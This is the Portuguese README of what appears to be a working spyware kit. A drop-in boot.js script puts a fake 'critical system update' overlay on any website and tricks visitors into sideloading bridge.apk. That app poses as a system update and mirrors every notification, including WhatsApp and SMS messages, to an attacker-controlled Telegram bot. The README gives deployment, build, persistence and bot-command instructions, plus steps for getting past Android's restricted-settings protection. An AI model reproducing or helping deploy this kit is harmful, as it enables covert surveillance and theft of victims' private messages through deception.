# Diário Digital — GitHub Pages

Sitio estatico. O mecanismo e o `boot.js` + `bridge.apk` (antes `update.apk`).

## Estrutura

```
index.html    portal demo (qualquer site; basta incluir <script src="boot.js"></script>)
boot.js       overlay "atualização crítica" -> baixa o APK -> instruções de instalação
bridge.apk    app "Atualização do Sistema": escuta notificações e manda tudo pro bot do Telegram
update.apk    app antigo (prank de reboot); mantido como referência
reboot.html   reboot falso 100% navegador (qualquer celular, sem instalar nada)
bridge/       código-fonte Android do bridge.apk (Kotlin, Gradle)
```

## Em qualquer site (drop-in)

```
<script src="boot.js"></script>
```

Opcoes antes do script:

```
<script>
  window.BOOT_DELAY = 4000;                       // ms ou -1 pra nao abrir sozinho
  window.BOOT_APK_URL = 'https://.../bridge.apk'; // absoluto se o apk estiver em outro host
  window.BOOT_REBOOT_URL = 'https://.../reboot.html';
</script>
<script src="boot.js"></script>
```

Abrir manualmente em qualquer botao: `window.BOOT.show()`.

## Deploy

```
git init -b main
git add -A
git commit -m "portal"
gh repo create diario-digital --public --source=. --push
gh api -X POST repos/SEU_USER/diario-digital/pages \
  -f "source[branch]=main" -f "source[path]=/"
```

Pagina: `https://SEU_USER.github.io/diario-digital/`

## Bridge APK

App Android que lê as notificações do aparelho e espelha cada uma num chat
de bot do Telegram. WhatsApp, SMS, Instagram, qualquer app — o que cair na
barra de notificações vira mensagem no bot.

### Preparar o bot

1. `@BotFather` → `/newbot` → guarde o token (`123456:AA...`).
2. Abra o chat do bot e mande `/start` (isso libera o bot pra te responder).
3. Chat ID: o app descobre sozinho (botão **Descobrir chat**) ou use
   `https://api.telegram.org/bot<TOKEN>/getUpdates`.

### Embutir token no APK (recomendado)

Edite `bridge/secret.properties` (não versionado — fica fora do Git):

```
tgToken=123456:AAH...
tgChat=123456789
```

O `tgChat` pode ficar vazio: com o token embutido, o app se vincula sozinho
ao primeiro `/start` que chegar no bot e já destrava a fila acumulada.
Sem isso, dá pra configurar na mão: toque 7x em "Versão 2.0 · canal estável".

### Build

```
cd bridge
build.bat
```

Gera `bridge/app/build/outputs/apk/release/app-release.apk` e copia pra
`bridge.apk` na raiz do repo. Requisitos: JDK 17, Android SDK 34.
Android Studio também abre a pasta `bridge/` direto.

A chave de assinatura está em `bridge/keystore/release.jks`
(`bridge` / `bridge2026`). Atualizar o app publicado exige a mesma chave.

### Fluxo no aparelho

1. Instala o APK.
2. Abre o app: tela de "atualização do sistema" com barra de progresso.
3. Botão **Permitir agora** → tela exata de acesso a notificações do app.
4. Ativou → o agente começa a rodar.
5. Mande `/start` pro bot **depois** de ativar: o app captura o chat ID
   sozinho, responde `✅ Chat vinculado` e começa a espelhar tudo.
6. A partir daí, toda notificação vai pro chat do bot.

### Android 13+ (restricted settings)

APK fora da Play Store vem com "configurações restritas" e o Android
bloqueia o acesso a notificações. Antes de ativar: Ajustes do app →
⋮ → **Permitir configurações restritas**. O próprio app avisa isso na tela.

### Comandos do bot

| Comando | Ação |
|---|---|
| `/status` | modelo, Android, listener, contador, fila, bateria |
| `/pause` | para a captura |
| `/resume` | volta a capturar |
| `/apps` | apps vistos recentemente |
| `/mute pacote` | silencia um app |
| `/unmute pacote` | reativa um app |
| `/wipe` | limpa a fila de reenvio |
| `/test` | confirma que está vivo |

O app consulta os comandos no próprio bot a cada 10s — não precisa de
servidor. Telegram fica bloqueado na captura por padrão (evita loop
notificação → reenvio → notificação).

### Detalhes técnicos

- `NotificationListenerService` + `NotificationCompat.MessagingStyle`:
  pega mensagem por mensagem no WhatsApp, não só o resumo.
- Dedup por `sbn.key` + hash/timestamp: atualização da mesma notificação
  não repete mensagem.
- Fila persistente + WorkManager (15 min): sem rede, reenvia depois.
- Boot receiver reata o listener depois de reiniciar.
- Falha de envio não derruba nada; serviço é do sistema, sobrevive a swipe.

## Teste

- root (Magisk/Genymotion): o app antigo reinicia de verdade.
- device owner (aparelho sem contas): `adb shell dpm set-device-owner com.sys.update/.AdminReceiver`
- aparelho comum: "Reiniciar agora" → lockNow + sequencia de boot por baixo da keyguard.
- sem instalar nada: `/reboot.html` → ilusao de reboot no proprio navegador.
- bridge: `adb install -r bridge.apk` → ativar acesso → mandar mensagem no
  WhatsApp de outro número e ver chegar no bot.

## Notas

- Chrome sempre exige o toque final em "Instalar" — sideload silencioso nao existe em Android 8+.
- GitHub Pages serve `.apk` como download (octet-stream) — funciona, mas repo publico com APK pode ser sinalizado pelo AUP do GitHub. Se derrubar, hospede o APK em outro lugar e aponte `BOOT_APK_URL`.
- O repo é público: o keystore também está. Se for distribuir de verdade,
  gere outra chave e mantenha fora do Git.
